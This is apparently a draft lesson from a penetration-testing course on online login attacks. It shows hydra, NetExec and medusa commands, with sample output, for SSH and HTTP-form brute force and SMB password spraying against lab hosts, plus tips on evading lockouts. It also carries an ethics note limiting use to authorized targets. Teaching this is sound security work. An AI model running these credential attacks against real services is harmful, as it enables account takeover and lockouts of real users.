---
title: Network Login Attacks (hydra, spraying)
status: draft
level: intermediate
time: 75 min
created: 2026-12-20
prerequisites: [04-password-attacks/01-wordlists-and-rules]
tools: [hydra, crackmapexec, netexec, medusa]
lab-safe: yes
---

# Lesson 04.03 — Network Login Attacks (hydra, spraying)

> After this lesson you can brute-force and password-spray network services (SSH, FTP, SMB, HTTP forms) against lab hosts, and know why spraying beats brute force in AD.

## 1. Concept

**Online attacks** try credentials against a live service, unlike offline cracking (Lesson 04.02). Two shapes:

- **Brute force:** many passwords against one account (risks lockout).
- **Password spraying:** one or two common passwords against many accounts (avoids lockout — the AD-safe approach).

Analogy: brute force is trying every key in one lock; spraying is trying the one master-key guess on every lock in the building.

New terms (→ `GLOSSARY.md`): **spraying**, **lockout policy**, **credential stuffing**.

## 2. Why it matters

- **Defender's view:** drives lockout thresholds, MFA, and alerting on many failed logins / one password across many accounts.
- **Attacker's view:** a single `Winter2026!` often unlocks a domain; reused creds from one cracked hash pivot everywhere (credential reuse).

## 3. Essential commands

| Command | What it does |
|---------|--------------|
| `hydra -l user -P rockyou.txt ssh://TARGET` | Brute one SSH user |
| `hydra -L users.txt -p 'Winter2026!' TARGET smb` | Spray one password over many users |
| `hydra -l admin -P pw.txt TARGET http-post-form "/login:user=^USER^&pass=^PASS^:Invalid"` | Brute an HTTP login form |
| `netexec smb TARGET -u users.txt -p 'P@ss' --continue-on-success` | SMB spray (NetExec/CME) |
| `netexec ssh TARGET -u user -p pw.txt` | SSH via NetExec |
| `medusa -h TARGET -u user -P pw.txt -M ssh` | Alternative brute tool |

The HTTP form string is `path:body_with_^USER^_^PASS^:failure_string`. Get the failure string from a wrong-login response.

## 4. Demonstration

**SSH brute (single user):**

```bash
hydra -l msfadmin -P /usr/share/wordlists/rockyou.txt -t 4 ssh://192.168.56.141
```

```text
[22][ssh] host: 192.168.56.141   login: msfadmin   password: msfadmin
```

**SMB password spray (many users, one password) — the safe AD pattern:**

```bash
netexec smb 192.168.56.10 -u users.txt -p 'Spring2026!' --continue-on-success
```

```text
SMB  192.168.56.10  [+] CORP\jdoe:Spring2026!
SMB  192.168.56.10  [-] CORP\asmith:Spring2026! STATUS_LOGON_FAILURE
```

**HTTP POST form brute:**

```bash
hydra -l admin -P pw.txt 192.168.56.141 http-post-form \
  "/login.php:username=^USER^&password=^PASS^:Invalid credentials"
```

What to notice: `-t 4` throttles threads (fast tools trip lockouts and crash weak services). For AD, spray *one* password per round with a delay, respecting the lockout policy you enumerated.

## 5. Hands-on practice

Target: *lab hosts only (Metasploitable, your AD lab).*

1. Brute the known SSH user on Metasploitable with hydra; confirm the found password.
2. Build a `users.txt` and spray one password with NetExec against a lab SMB host.
3. Capture a failed web login in Burp; extract the failure string.
4. Run the hydra `http-post-form` attack using that string.
5. Note the lockout risk: how many attempts before a real AD policy locks an account?

## 6. Verification

- [ ] I recovered a valid credential against a live service.
- [ ] I ran a password spray (one password, many users).
- [ ] I built a working `http-post-form` string from a real failure response.
- [ ] I can explain why spraying is safer than brute force in AD.

## 7. Check yourself

1. Difference between brute force and password spraying?
2. Why does spraying avoid account lockouts?
3. What three parts make up hydra's `http-post-form` argument?
4. Why throttle threads (`-t`) against real services?

(Answers at the bottom.)

## 8. Ethics and safety note

Online attacks are noisy and can lock out real users or crash services — a real availability impact. Only against lab/authorized hosts, throttled, and never a password spray against a production directory without explicit, written permission and a known lockout policy. See `01-docs/ETHICS-AND-LEGAL.md`.

## 9. Documentation

Save the service, tool, wordlist, and found credential (redacted in writeups) to `12-labs/<box>/`. Commit:

```bash
git add -A && git commit -m "redteam: add password 04.03 (network login attacks)"
```

## Troubleshooting

| Problem | Likely cause | Fix |
|---------|--------------|-----|
| All logins "fail" | Wrong failure string | Capture a real wrong-login response; use its exact text |
| Service crashes | Too many threads | Lower `-t`; add delays; use NetExec spray |
| Accounts locking | Brute vs policy | Switch to spraying, one password per round, add `--delay` |
| SMB `STATUS_LOGON_FAILURE` everywhere | Wrong domain/format | Set domain (`-d CORP`), check username format |

## Further reading

- NetExec/CrackMapExec wiki; THC-Hydra docs; HackTricks "Brute Force" and "Password Spraying".

## Answers

1. Brute force = many passwords vs one account; spraying = one/few passwords vs many accounts.
2. It stays under the per-account failure threshold by trying each account only once (or rarely) per round.
3. The request path, the POST body with `^USER^`/`^PASS^` placeholders, and the failure-indicator string.
4. Fast parallel attempts crash fragile services and trip lockouts/rate limits, ruining reliability and stealth.
